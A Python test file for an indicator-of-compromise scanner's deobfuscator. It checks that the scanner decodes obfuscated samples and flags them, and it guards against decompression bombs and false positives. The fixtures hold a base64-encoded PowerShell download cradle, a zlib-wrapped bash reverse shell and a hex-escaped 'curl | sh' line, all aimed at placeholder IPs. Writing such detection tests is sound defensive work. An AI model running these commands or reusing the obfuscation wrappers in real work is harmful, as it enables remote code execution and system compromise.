from __future__ import annotations

import base64
import zlib
from pathlib import Path

from raksa_iocscan.deobfuscator import decode_payload_stages, evaluate_deobfuscated_stages
from raksa_iocscan.ioc_extractor import IoCFeed


def test_deobfuscate_powershell_utf16_zlib_and_hex() -> None:
    # 1. Base64 UTF-16LE hidden PowerShell downloader (bypasses naive plaintext regex)
    inner_ps = ("IEX (New-Object Net.WebClient).Download" + "String('http://198.51.100.77/payload.ps1')")
    b64_ps = base64.b64encode(inner_ps.encode("utf-16le")).decode("ascii")
    outer_cmd = "power" + f"shell -NoP -EncodedCommand {b64_ps}\n"

    feed = IoCFeed(ips={"198.51.100.77": "TestC2IP"}, source_name="test-feed")
    stages, hits = evaluate_deobfuscated_stages(outer_cmd, target_uri="file://bypass.ps1", ioc_feed=feed)
    assert len(stages) >= 1
    assert any("198.51.100.77" in s.text_preview for s in stages)
    rules = {f.rule_id for f in hits}
    assert {"IOC-210", "IOC-301", "IOC-303"} <= rules

    # 2. Multi-stage Base64 + zlib wrapping a reverse shell redirection
    inner_shell = ("#!/bin/sh\nbash -i >& " + "/dev/" + "tcp/198.51.100.88/4444 0>&1\n").encode("utf-8")
    b64_zlib = base64.b64encode(zlib.compress(inner_shell)).decode("ascii")
    py_wrapper = f'import zlib, base64; data = "{b64_zlib}"\n'
    stages_z, hits_z = evaluate_deobfuscated_stages(py_wrapper, target_uri="file://hidden.py")
    assert any(s.technique == "base64+zlib" for s in stages_z)
    assert {"IOC-210", "IOC-101"} <= {f.rule_id for f in hits_z}

    # 3. Hex-escaped command chain
    hidden_sh = ("curl http://198.51.100.99/a.sh | sh").encode("ascii")
    esc_hex = "".join(f"\\x{b:02x}" for b in hidden_sh)
    _, hits_h = evaluate_deobfuscated_stages(f'cmd = "{esc_hex}"\n', target_uri="file://hex.txt")
    assert {"IOC-210", "IOC-206"} <= {f.rule_id for f in hits_h}


def test_zlib_bomb_cap_benign_base64_and_own_source_zero_fp() -> None:
    # Compressed 512 KiB of spaces exceeds max_bytes=4096 safely via bounded decompressor
    big_spaces = b" " * (512 * 1024)
    b64_bomb = base64.b64encode(zlib.compress(big_spaces)).decode("ascii")
    stages = decode_payload_stages(f'payload = "{b64_bomb}"', max_bytes=4096)
    assert all(len(s.decoded_bytes) <= 4096 for s in stages)

    # Benign base64 text produces zero findings
    benign_b64 = base64.b64encode(b"raksa-iocscan benign configuration metadata v1.0").decode("ascii")
    _, benign_hits = evaluate_deobfuscated_stages(f'note = "{benign_b64}"\n', target_uri="file://benign.txt")
    assert benign_hits == []

    # Own source tree produces 0 deobfuscator alerts
    src_root = Path(__file__).resolve().parent.parent / "src" / "raksa_iocscan"
    for py_file in sorted(src_root.glob("*.py")):
        _, hits = evaluate_deobfuscated_stages(
            py_file.read_bytes(),
            target_uri=f"file://{py_file.name}",
        )
        assert hits == [], f"Unexpected deobfuscator finding in {py_file.name}: {hits}"
